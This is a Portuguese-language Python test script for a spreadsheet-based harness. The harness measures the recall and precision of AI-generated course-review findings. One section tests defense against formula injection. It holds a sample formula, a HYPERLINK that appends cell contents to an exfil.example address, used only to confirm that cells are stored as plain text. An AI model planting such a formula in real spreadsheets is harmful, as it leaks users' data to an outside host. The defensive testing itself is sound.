"""
scripts/testar_gabarito.py
==========================

Verifica o arnes de medicao do gabarito (`scripts/gabarito.py`) a custo zero:
sem banco, sem IA, sem rede. Planilha de verdade escrita e lida de volta numa
pasta temporaria.

    python -m scripts.testar_gabarito

O que ele trava, e por que cada coisa
-------------------------------------
1. **Celula em branco nao vale "nao ha erro".** E o mesmo defeito do parecer
   andragogico (criterio nao respondido virando "Atende") e da revisao que
   terminava "Concluido Parcial" com zero apontamentos: ausencia de resposta lida
   como resposta favoravel. Aqui o efeito seria pior que cosmetico — branco
   contado como "sem erro" tira a linha do denominador do recall, e o recall SOBE
   exatamente por causa do que ninguem leu.

2. **A ida e a volta da planilha.** O comparador acha as colunas pelo NOME. Se o
   gerador renomear uma coluna, nada explode: o comparador simplesmente nao acha o
   julgamento e imprime "precisao nao medida", que se le como "ainda nao fizemos"
   em vez de "o arnes quebrou". Por isso o teste escreve o arquivo com o gerador
   real e o le com o leitor real.

3. **A chave que colapsou ocorrencias em 2026-08-02.** Num DOCX, `arquivo` e
   `elemento` sao constantes; a chave precisa ser a ancora, senao 30 ocorrencias
   distintas viram uma so — foi o defeito USO-3, e o E2E so o pegou depois de
   ganhar um fixture de DOCX. O mesmo risco existe aqui, e por isso o caso do
   DOCX e explicito.

4. **Recall indefinido nao e recall zero.** Sem trecho marcado com erro, a divisao
   nao existe. Devolver 0,0 diria "o sistema nao achou nada", que e uma afirmacao
   sobre o sistema, quando o fato e uma afirmacao sobre o gabarito.

5. **O CASAMENTO entre os dois lados** (secao 6, criada em 2026-08-09 depois de o
   arnes ser rodado contra material real pela primeira vez). Ate aqui este teste
   fabricava as duas listas com a MESMA convencao, entao a peca ficava verde com
   o encaixe quebrado — a familia do ROB-1. Medido na revisao #49: **0 de 43
   apontamentos casavam**, e o comparador teria impresso "recall 0%".

   Duas causas, e o teste planta as duas:

   - a ancora chega como **dict Python** no fragmento reextraido e como **string
     JSON** no apontamento gravado. Mesmo lugar, texto diferente;
   - o apontamento aponta um **pedaco de dentro** do fragmento: so 15 dos 39 com
     ancora coincidiam exatamente; 24 sao subtrechos. Igualdade de chave chamaria
     esses 24 de "erro que o sistema nao achou" — inventando falha onde houve
     acerto, que e o pior sentido possivel para um numero que vai decidir troca
     de fornecedor.
"""

import os
import shutil
import sys
import tempfile

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from app.services.planilha import limpar_para_xlsx   # noqa: E402
from scripts.gabarito import (            # noqa: E402
    COL_DESCARTADO,
    COL_E_REAL,
    COL_TEM_ERRO,
    calcular_metricas,
    casar_com_trecho,
    chave_de_trecho,
    gerar_planilha_achados,
    gerar_planilha_trechos,
    indexar_trechos,
    interpretar_marca,
    _ler_marcado,
)

VERDE = "  [ok]"
VERMELHO = "  [FALHA]"

_total = 0
_falhas: list[str] = []


def checar(descricao: str, condicao: bool) -> None:
    global _total
    _total += 1
    if condicao:
        print(f"{VERDE} {descricao}")
    else:
        print(f"{VERMELHO} {descricao}")
        _falhas.append(descricao)


# --------------------------------------------------------------------------
# Dubles: o minimo que as duas planilhas leem dos objetos do banco.
# --------------------------------------------------------------------------
class RevisaoFalsa:
    id = 99
    nome_arquivo_original = "curso-de-teste.docx"
    data_criacao = "2026-08-03 10:00:00"
    caminho_arquivo_temp = "/nao/existe.docx"


class ApontamentoFalso:
    _proximo_id = 1

    def __init__(self, arquivo, ancora, trecho, tela="1.1 Abertura"):
        self.id = ApontamentoFalso._proximo_id
        ApontamentoFalso._proximo_id += 1
        self.arquivo = arquivo
        self.ancora = ancora
        self.trecho_original = trecho
        self.sugestao = "sugestao"
        self.justificativa = "justificativa"
        self.categoria = "Ortografia"
        self.severidade = "Media"
        self.escopo = "Texto"
        self.status = "Pendente"
        self.tela_estimada = tela
        self.tela_rotulo = tela


def bloco(titulo: str) -> None:
    print(f"\n--- {titulo} ---")


# --------------------------------------------------------------------------
# 1. Marcacao S/N
# --------------------------------------------------------------------------
bloco("1. Interpretacao da marca do especialista")

for entrada, esperado in (
    ("S", True), ("s", True), ("sim", True), ("SIM", True), ("1", True),
    ("N", False), ("n", False), ("nao", False), ("não", False), ("0", False),
):
    checar(f"{entrada!r} -> {esperado}", interpretar_marca(entrada) is esperado)

checar("celula vazia -> None (nao respondido, NUNCA 'sem erro')",
       interpretar_marca("") is None)
checar("celula None -> None", interpretar_marca(None) is None)
checar("so espacos -> None", interpretar_marca("   ") is None)
checar("texto fora do vocabulario ('talvez') -> None, nao False",
       interpretar_marca("talvez") is None)

# --------------------------------------------------------------------------
# 2. Chave de casamento
# --------------------------------------------------------------------------
bloco("2. Chave que liga trecho e apontamento")

checar("com ancora de intervalo, a chave e do tipo 's'",
       chave_de_trecho("a.html", '{"ini":1,"fim":5}', "texto").startswith("g2|s|"))
checar("ancora de caminho .json (sem intervalo) vira chave 'c'",
       chave_de_trecho("a.json", '{"t":"json","cam":"a.b[0]"}', "x")
       .startswith("g2|c|"))
checar("sem ancora, cai para arquivo + texto normalizado",
       chave_de_trecho("a.html", None, "texto").startswith("g2|t|"))

# O defeito USO-3: num DOCX arquivo e elemento sao constantes.
k1 = chave_de_trecho("word/document.xml", '{"ini":10,"fim":20}', "Titulo")
k2 = chave_de_trecho("word/document.xml", '{"ini":90,"fim":99}', "Titulo")
checar("DOCX: duas ocorrencias do MESMO texto no MESMO arquivo nao colidem "
       "(defeito USO-3 de 2026-08-02)", k1 != k2)

checar("mesma ancora e mesmo arquivo -> mesma chave",
       chave_de_trecho("a.html", '{"ini":1,"fim":2}', "x")
       == chave_de_trecho("a.html", '{"ini":1,"fim":2}', "y"))

# O defeito de 2026-08-09, na forma exata em que ele existia: a MESMA ancora
# escrita como dict Python (fragmento reextraido) e como string JSON (banco).
checar("ancora como dict e como string JSON produzem a MESMA chave "
       "(era 0 de 43 na revisao #49)",
       chave_de_trecho("config.js", {"t": "span", "ini": 159, "fim": 173, "cod": "js2"}, "x")
       == chave_de_trecho("config.js", '{"t":"span","ini":159,"fim":173,"cod":"js2"}', "x"))
checar("...e o `repr` de dict (aspas simples) tambem",
       chave_de_trecho("config.js", "{'t': 'span', 'ini': 159, 'fim': 173}", "x")
       == chave_de_trecho("config.js", '{"t":"span","ini":159,"fim":173}', "x"))
checar("ordem dos campos no JSON nao muda a chave",
       chave_de_trecho("a.js", '{"fim":9,"ini":1}', "x")
       == chave_de_trecho("a.js", '{"ini":1,"fim":9}', "x"))
checar("ancora ilegivel nao explode: cai para o texto",
       chave_de_trecho("a.js", "{lixo", "Bom dia").startswith("g2|t|"))
checar("sem ancora: espaco a mais no texto nao muda a chave",
       chave_de_trecho("a.html", None, "Bom  dia")
       == chave_de_trecho("a.html", None, "bom dia"))
checar("sem ancora: arquivos diferentes -> chaves diferentes",
       chave_de_trecho("a.html", None, "x") != chave_de_trecho("b.html", None, "x"))

# --------------------------------------------------------------------------
# 3. Aritmetica de recall e precisao
# --------------------------------------------------------------------------
bloco("3. Recall e precisao")

trechos = [
    {"chave": "k1", "tem_erro": True,  "rotulo": "tela 1 | erro achado"},
    {"chave": "k2", "tem_erro": True,  "rotulo": "tela 2 | erro perdido"},
    {"chave": "k3", "tem_erro": False, "rotulo": "tela 3 | limpo"},
    {"chave": "k4", "tem_erro": None,  "rotulo": "tela 4 | nao lido"},
]
apont = [
    {"chave": "k1", "e_real": True},
    {"chave": "k3", "e_real": False},   # falso positivo sobre trecho limpo
]
m = calcular_metricas(trechos, apont)

checar("recall = 1 de 2 marcados com erro = 50%", abs(m["recall"] - 0.5) < 1e-9)
checar("o trecho nao lido NAO entra em 'respondidos'", m["trechos_respondidos"] == 3)
checar("o trecho nao lido NAO conta como 'sem erro'", m["trechos_com_erro"] == 2)
checar("o erro perdido aparece na lista de perdidos",
       m["perdidos"] == ["tela 2 | erro perdido"])
checar("precisao = 1 real de 2 julgados = 50%", abs(m["precisao"] - 0.5) < 1e-9)
checar("apontamento sobre trecho marcado SEM erro e contado",
       m["sobre_trecho_limpo"] == 1)

m_vazio = calcular_metricas(
    [{"chave": "k1", "tem_erro": False, "rotulo": "x"}], [{"chave": "k9", "e_real": None}]
)
checar("sem nenhum erro marcado, recall e None — nao 0,0", m_vazio["recall"] is None)
checar("sem julgamento, precisao e None — nao 0,0", m_vazio["precisao"] is None)

m_branco = calcular_metricas(
    [{"chave": "k1", "tem_erro": None, "rotulo": "x"},
     {"chave": "k2", "tem_erro": True, "rotulo": "y"}],
    [{"chave": "k2", "e_real": None}],
)
checar("planilha quase toda em branco: recall usa so o que foi respondido",
       m_branco["trechos_com_erro"] == 1 and m_branco["recall"] == 1.0)
checar("...e o total continua declarando as linhas em branco",
       m_branco["trechos_total"] == 2 and m_branco["trechos_respondidos"] == 1)

# --------------------------------------------------------------------------
# 4. Texto de cliente que o formato XLSX proibe
# --------------------------------------------------------------------------
bloco("4. Caractere de controle no texto do cliente")

checar("tab vertical (\\x0b) e removido", limpar_para_xlsx("a\x0bb") == "ab")
checar("form feed (\\x0c) e removido", limpar_para_xlsx("a\x0cb") == "ab")
checar("nulo (\\x00) e removido", limpar_para_xlsx("a\x00b") == "ab")
checar("DEL (\\x7f) e removido", limpar_para_xlsx("a\x7fb") == "ab")
checar("nova linha e PRESERVADA (trecho de duas linhas continua com duas)",
       limpar_para_xlsx("a\nb") == "a\nb")
checar("tab e retorno sao PRESERVADOS", limpar_para_xlsx("a\tb\rc") == "a\tb\rc")
checar("acento e emoji passam intactos", limpar_para_xlsx("ação 🙂") == "ação 🙂")
checar("nao-texto passa intacto (numero nao vira string)",
       limpar_para_xlsx(7) == 7 and limpar_para_xlsx(None) is None)

# A prova de que isso importa: sem a limpeza, o openpyxl RECUSA a celula.
from openpyxl import Workbook as _WB   # noqa: E402
_ws = _WB().active
try:
    _ws.append(["texto\x0bproibido"])
    checar("openpyxl recusa caractere de controle (por isso a limpeza existe)", False)
except Exception:
    checar("openpyxl recusa caractere de controle (por isso a limpeza existe)", True)
_ws.append([limpar_para_xlsx("texto\x0bproibido")])
checar("depois de limpo, a mesma celula entra sem erro", True)

# --------------------------------------------------------------------------
# 5. Ida e volta da planilha (o gerador e o leitor concordam?)
# --------------------------------------------------------------------------
bloco("5. Ida e volta pela planilha real")

pasta = tempfile.mkdtemp(prefix="testar_gabarito_")
try:
    frags = [
        # O primeiro traz um \x0b de proposito: e o caractere que faria a geracao
        # da planilha morrer no meio se a limpeza nao existisse.
        {"arquivo": "word/document.xml", "texto": "Primeiro\x0b texto",
         "elemento": "traducao", "tela": "1.1 Abertura", "ancora": '{"ini":1,"fim":9}'},
        {"arquivo": "word/document.xml", "texto": "Segundo texto",
         "elemento": "traducao", "tela": "1.2 Missao", "ancora": '{"ini":20,"fim":33}'},
        {"arquivo": "word/document.xml", "texto": "Terceiro sem ancora",
         "elemento": "traducao", "tela": "1.3 Fim", "ancora": None},
    ]
    p_trechos = os.path.join(pasta, "t.xlsx")
    n = gerar_planilha_trechos(frags, RevisaoFalsa(), "docx", p_trechos)
    checar("planilha de trechos escrita com uma linha por fragmento", n == 3)
    checar("arquivo existe em disco", os.path.exists(p_trechos))

    lidos = _ler_marcado(p_trechos, "Trechos", COL_TEM_ERRO)
    checar("o leitor encontra as 3 linhas pelo nome das colunas", len(lidos) == 3)
    checar("recem-gerada, toda marca vem None (ninguem preencheu ainda)",
           all(linha["marca"] is None for linha in lidos))
    checar("a chave sobrevive a ida e volta",
           lidos[0]["chave"] == chave_de_trecho(
               frags[0]["arquivo"], frags[0]["ancora"], frags[0]["texto"]))
    checar("o rotulo do perdido carrega tela e texto, para ser acionavel",
           "1.1 Abertura" in lidos[0]["rotulo"]
           and "Primeiro texto" in lidos[0]["rotulo"])

    # Preenche como o especialista faria e conferi o ciclo inteiro.
    from openpyxl import load_workbook
    wb = load_workbook(p_trechos)
    ws = wb["Trechos"]
    cab = [str(c.value) for c in ws[1]]
    col = cab.index(COL_TEM_ERRO) + 1
    ws.cell(row=2, column=col, value="S")
    ws.cell(row=3, column=col, value="N")
    # linha 4 fica em branco de proposito
    wb.save(p_trechos)

    lidos = _ler_marcado(p_trechos, "Trechos", COL_TEM_ERRO)
    marcas = [linha["marca"] for linha in lidos]
    checar("marcacao S/N/branco volta como True/False/None", marcas == [True, False, None])

    apontamentos = [
        ApontamentoFalso("word/document.xml", '{"ini":1,"fim":9}', "Primeiro texto"),
    ]
    p_achados = os.path.join(pasta, "a.xlsx")
    n = gerar_planilha_achados(apontamentos, RevisaoFalsa(), p_achados)
    checar("planilha de achados escrita com uma linha por apontamento", n == 1)

    lidos_a = _ler_marcado(p_achados, "Achados", COL_E_REAL)
    checar("o leitor de achados acha a coluna de julgamento", len(lidos_a) == 1)
    checar("o achado e identificado pelo ID do apontamento, nao pelo lugar "
           "(dois achados no mesmo paragrafo precisam de duas linhas de "
           "julgamento)", lidos_a[0]["chave"] == f"ap:{apontamentos[0].id}")

    # O ciclo completo: planilha preenchida -> casamento -> metrica. E o
    # caminho que o `comparar` percorre, e o unico lugar onde os dois lados se
    # encontram de verdade.
    trechos_finais = [
        {"chave": t["chave"], "tem_erro": t["marca"], "rotulo": t["rotulo"],
         "descartado": t["descartado"]}
        for t in lidos
    ]
    indice_ciclo = indexar_trechos(t["chave"] for t in trechos_finais)
    apont_finais = [{
        "chave": casar_com_trecho(
            apontamentos[0].arquivo, apontamentos[0].ancora,
            apontamentos[0].trecho_original, indice_ciclo,
        ),
        "e_real": True,
    }]
    checar("no ciclo real, o apontamento CASA com o trecho marcado",
           apont_finais[0]["chave"] == lidos[0]["chave"])
    m_ciclo = calcular_metricas(trechos_finais, apont_finais)
    checar("ciclo completo: recall 100% (o unico erro marcado foi apontado)",
           m_ciclo["recall"] == 1.0)
    checar("ciclo completo: precisao 100% (o unico apontamento e real)",
           m_ciclo["precisao"] == 1.0)

    # A aba de instrucoes precisa existir: sem ela a planilha chega sem contexto.
    wb = load_workbook(p_trechos)
    checar("a planilha traz a aba 'Como preencher'", "Como preencher" in wb.sheetnames)
    texto_instr = "\n".join(
        str(c.value) for row in wb["Como preencher"].iter_rows() for c in row if c.value
    )
    checar("as instrucoes dizem que branco sai da conta",
           "nao respondido" in texto_instr.lower() or "branco" in texto_instr.lower())
    checar("as instrucoes explicam por que a planilha esconde os achados",
           "concordancia" in texto_instr.lower())

    # Planilha adulterada: coluna renomeada deve FALAR, nao passar batido.
    wb = load_workbook(p_trechos)
    wb["Trechos"].cell(row=1, column=col, value="tem erro?")
    p_quebrado = os.path.join(pasta, "quebrado.xlsx")
    wb.save(p_quebrado)
    try:
        _ler_marcado(p_quebrado, "Trechos", COL_TEM_ERRO)
        checar("coluna renomeada falha alto em vez de devolver vazio", False)
    except SystemExit as e:
        checar("coluna renomeada falha alto em vez de devolver vazio",
               COL_TEM_ERRO in str(e))

    try:
        _ler_marcado(p_trechos, "AbaQueNaoExiste", COL_TEM_ERRO)
        checar("aba inexistente falha alto e lista as abas presentes", False)
    except SystemExit as e:
        checar("aba inexistente falha alto e lista as abas presentes",
               "Trechos" in str(e))

    # A coluna de descarte tem de sobreviver a ida e volta — e vir OCULTA, para
    # nao contar a quem marca que a IA nunca viu aquele trecho.
    wb = load_workbook(p_trechos)
    ws = wb["Trechos"]
    cab = [str(c.value) for c in ws[1]]
    checar("a planilha de trechos traz a coluna de descarte", COL_DESCARTADO in cab)
    letra = ws.cell(row=1, column=cab.index(COL_DESCARTADO) + 1).column_letter
    checar("a coluna de descarte vem OCULTA (nao pode enviesar a marcacao)",
           ws.column_dimensions[letra].hidden)
finally:
    shutil.rmtree(pasta, ignore_errors=True)

# --------------------------------------------------------------------------
# 6. Casamento apontamento -> trecho (o encaixe, nao a peca)
# --------------------------------------------------------------------------
bloco("6. Casamento entre o apontamento e o trecho onde ele cai")

# Um paragrafo extraido, do jeito que o worker o entrega: ancora como DICT.
paragrafo = {"arquivo": "config.js", "texto": "Sempre compare a margem EBITDA "
             "com a media do setor.",
             "ancora": {"t": "span", "ini": 8500, "fim": 8800, "cod": "js2"}}
vizinho = {"arquivo": "config.js", "texto": "Outro paragrafo.",
           "ancora": {"t": "span", "ini": 9000, "fim": 9100, "cod": "js2"}}
sem_ancora = {"arquivo": "tela.html", "texto": "Bem-vindo ao curso",
              "ancora": None}
caminho_json = {"arquivo": "dados.json", "texto": "Titulo",
                "ancora": {"t": "json", "cam": "telas[0].titulo"}}

chaves = [chave_de_trecho(f["arquivo"], f["ancora"], f["texto"])
          for f in (paragrafo, vizinho, sem_ancora, caminho_json)]
indice = indexar_trechos(chaves)

checar("indice nao acusa chave antiga numa planilha recem-gerada",
       indice["antigas"] == 0)

# O caso que quebrava: o apontamento e um PEDACO de dentro do paragrafo, e a
# ancora dele veio do banco como string JSON.
casada = casar_com_trecho(
    "config.js", '{"t":"span","ini":8584,"fim":8736,"cod":"js2"}',
    "a margem EBITDA", indice)
checar("apontamento que e SUBTRECHO do paragrafo casa com ele "
       "(24 dos 39 da revisao #49 sao assim)", casada == chaves[0])

checar("apontamento com a ancora IDENTICA a do trecho casa",
       casar_com_trecho("config.js", '{"t":"span","ini":8500,"fim":8800}', "x",
                        indice) == chaves[0])

checar("apontamento no intervalo do vizinho casa com o VIZINHO, nao com o "
       "primeiro", casar_com_trecho("config.js", '{"ini":9010,"fim":9050}',
                                    "x", indice) == chaves[1])

checar("intervalo que nao toca nenhum trecho nao casa (nao inventa lugar)",
       casar_com_trecho("config.js", '{"ini":50000,"fim":50010}', "x",
                        indice) is None)

checar("mesmo intervalo, OUTRO arquivo, nao casa",
       casar_com_trecho("outro.js", '{"ini":8584,"fim":8736}', "x",
                        indice) is None)

# Sobreposicao parcial em dois trechos: vence o de maior interseccao. Sem isso o
# apontamento seria atribuido a um lugar quase arbitrario (o primeiro da lista),
# e o erro marcado no OUTRO trecho apareceria como "nao achado".
muitos = indexar_trechos([
    chave_de_trecho("a.js", {"ini": 0, "fim": 100}, "A"),
    chave_de_trecho("a.js", {"ini": 100, "fim": 400}, "B"),
])
checar("sobreposicao em dois trechos: vence o de MAIOR interseccao",
       casar_com_trecho("a.js", '{"ini":90,"fim":300}', "x", muitos)
       == chave_de_trecho("a.js", {"ini": 100, "fim": 400}, "B"))

checar("insercao (largura zero) casa por contencao, nao por area",
       casar_com_trecho("a.js", '{"ini":150,"fim":150}', "x", muitos)
       == chave_de_trecho("a.js", {"ini": 100, "fim": 400}, "B"))

checar("apontamento SEM ancora casa pelo texto normalizado",
       casar_com_trecho("tela.html", None, "Bem-vindo  ao   curso", indice)
       == chaves[2])
checar("...e o mesmo texto em OUTRO arquivo nao casa",
       casar_com_trecho("outra.html", None, "Bem-vindo ao curso", indice) is None)
checar("ancora de caminho .json casa por igualdade de caminho",
       casar_com_trecho("dados.json", '{"t":"json","cam":"telas[0].titulo"}',
                        "Titulo", indice) == chaves[3])

# Planilha da versao anterior: tem de PARAR, nao calcular 0%.
antigo = indexar_trechos(["a:config.js::{'t': 'span', 'ini': 1}", "g2|t|a.html|x"])
checar("chave do formato antigo e contada como antiga",
       antigo["antigas"] == 1)

# --------------------------------------------------------------------------
# 7. Perdido pela IA x descartado antes dela
# --------------------------------------------------------------------------
bloco("7. As duas causas de 'o sistema nao achou'")

m_causas = calcular_metricas(
    [
        {"chave": "g2|t|a|1", "tem_erro": True, "rotulo": "achado", "descartado": ""},
        {"chave": "g2|t|a|2", "tem_erro": True, "rotulo": "a IA perdeu",
         "descartado": ""},
        {"chave": "g2|t|a|3", "tem_erro": True, "rotulo": "filtro tirou",
         "descartado": "Marcacao de codigo"},
    ],
    [{"chave": "g2|t|a|1", "e_real": True}],
)
checar("recall conta os TRES no denominador (o descartado nao some da conta)",
       m_causas["trechos_com_erro"] == 3
       and abs(m_causas["recall"] - 1 / 3) < 1e-9)
checar("o erro que a IA recebeu e perdeu vai para a lista dela",
       m_causas["perdidos"] == ["a IA perdeu"])
checar("o erro em trecho descartado vai para a OUTRA lista, com o motivo",
       m_causas["perdidos_no_descarte"] == ["[Marcacao de codigo] filtro tirou"])

# Achado visual nao tem trecho: nao pode contar como falha de casamento.
m_visual = calcular_metricas(
    [{"chave": "g2|t|a|1", "tem_erro": True, "rotulo": "x"}],
    [
        {"chave": "g2|t|a|1", "e_real": True, "esperava_casar": True},
        {"chave": None, "e_real": True, "esperava_casar": False},   # visual
        {"chave": None, "e_real": True, "esperava_casar": True},    # de texto
    ],
)
checar("achado visual fica FORA da conta de casamento (33 de 37 na #52)",
       m_visual["apontamentos_visuais"] == 1
       and m_visual["apontamentos_que_esperavam_casar"] == 2)
checar("apontamento de texto que nao casou continua sendo contado",
       m_visual["apontamentos_sem_casamento"] == 1)

# --------------------------------------------------------------------------
# A3 (2026-09-01): o XLSX entregue nao executa formula vinda do curso
# --------------------------------------------------------------------------
# O `openpyxl` decide o tipo da celula pelo VALOR: string que comeca com `=`
# nao vira texto, vira celula de FORMULA de verdade, e o XML sai
# `<c><f>1+1</f><v /></c>` — sem valor em cache, entao o Excel recalcula ao
# abrir. Medido com a versao instalada (3.1.5): `=`, sim; `+`, `-` e `@`, nao.
#
# Tres campos livres alimentam essas celulas, e nenhum deles e nosso:
# `trecho_original` vem do CURSO DO CLIENTE, `sugestao` vem da IA e
# `observacao_revisor` vem de quem tria. E o XLSX e o artefato que o revisor
# manda para fora.
#
# O dano provavel nao e seguranca, e CORRUPCAO DE ENTREGA: um curso de Excel
# ou de estatistica tem trechos que comecam com `=`, e no relatorio eles
# aparecem como valor calculado ou `#NAME?` — a coluna que existe para
# conferir a correcao passa a mostrar outra coisa que nao o texto do curso.
#
# Estas verificacoes LEEM O XML GRAVADO, e nao o valor de volta pelo openpyxl:
# reler pela mesma biblioteca devolveria a string e ficaria verde com o
# defeito presente. Mesma razao de o `testar_legendas` comparar bytes.
bloco("A3. O XLSX entregue nao executa formula vinda do curso")

import io as _io                                              # noqa: E402
import zipfile as _zip                                        # noqa: E402

from openpyxl import Workbook                                 # noqa: E402

from app.services.planilha import escrever_texto              # noqa: E402


def _xml_da_planilha(valores, escritor) -> str:
    wb = Workbook()
    ws = wb.active
    for i, v in enumerate(valores, start=1):
        escritor(ws, i, 1, v)
    buf = _io.BytesIO()
    wb.save(buf)
    buf.seek(0)
    with _zip.ZipFile(buf) as z:
        return z.read("xl/worksheets/sheet1.xml").decode("utf-8")


_PERIGOSOS = [
    "=1+1",
    '=HYPERLINK("http://exfil.example/"&A1,"clique")',
    "=SOMA(A1:A9)",
]
_INOFENSIVOS = ["+1", "-1", "@SUM(1)", "texto normal", "a = b"]

_xml = _xml_da_planilha(_PERIGOSOS + _INOFENSIVOS, escrever_texto)
checar("nenhuma celula de FORMULA no XML gravado — a barreira e o tipo da "
       "celula, nao a sanitizacao do texto",
       "<f>" not in _xml)

# O texto continua EXATAMENTE o do cliente: o `=` nao foi removido, escapado
# nem prefixado. Sanitizar trocaria um defeito por outro — o revisor precisa
# ver o trecho como ele esta no curso.
for _v in _PERIGOSOS:
    _esperado = (_v.replace("&", "&amp;").replace("<", "&lt;")
                 .replace(">", "&gt;"))
    checar(f"e o texto {_v[:24]!r} chega INTEIRO, sem sanitizacao",
           _esperado in _xml)

# CONTROLE. Sem ele, esta secao ficaria verde numa versao do openpyxl que
# nunca criasse `<f>` — provando nada. E a licao do coletor de CSP de
# 2026-08-04: a medicao tem de acusar o defeito quando ele existe.
_xml_cru = _xml_da_planilha(
    ["=1+1"], lambda ws, l, c, v: ws.cell(row=l, column=c, value=v)
)
checar("CONTROLE: escrever pelo `ws.cell` direto AINDA produz formula",
       "<f>" in _xml_cru)

# Nao-texto continua nao-texto: forcar 's' num numero ou numa data destruiria
# a formatacao da planilha, e o problema nunca foi deles.
_wb = Workbook()
_ws = _wb.active
checar("numero continua NUMERO — a correcao so alcanca texto",
       escrever_texto(_ws, 1, 1, 42).data_type == "n")
checar("e string continua string",
       escrever_texto(_ws, 2, 1, "42").data_type == "s")
checar("caractere de controle continua sendo removido (o motivo original "
       "desta funcao nao se perdeu)",
       escrever_texto(_ws, 3, 1, "a\x0bb").value == "ab")

# --------------------------------------------------------------------------
print("\n" + "=" * 70)
if _falhas:
    print(f"  {len(_falhas)} de {_total} verificacoes FALHARAM:")
    for f in _falhas:
        print(f"    - {f}")
    print("=" * 70)
    raise SystemExit(1)
print(f"  {_total} verificacoes, todas OK.")
print("=" * 70)
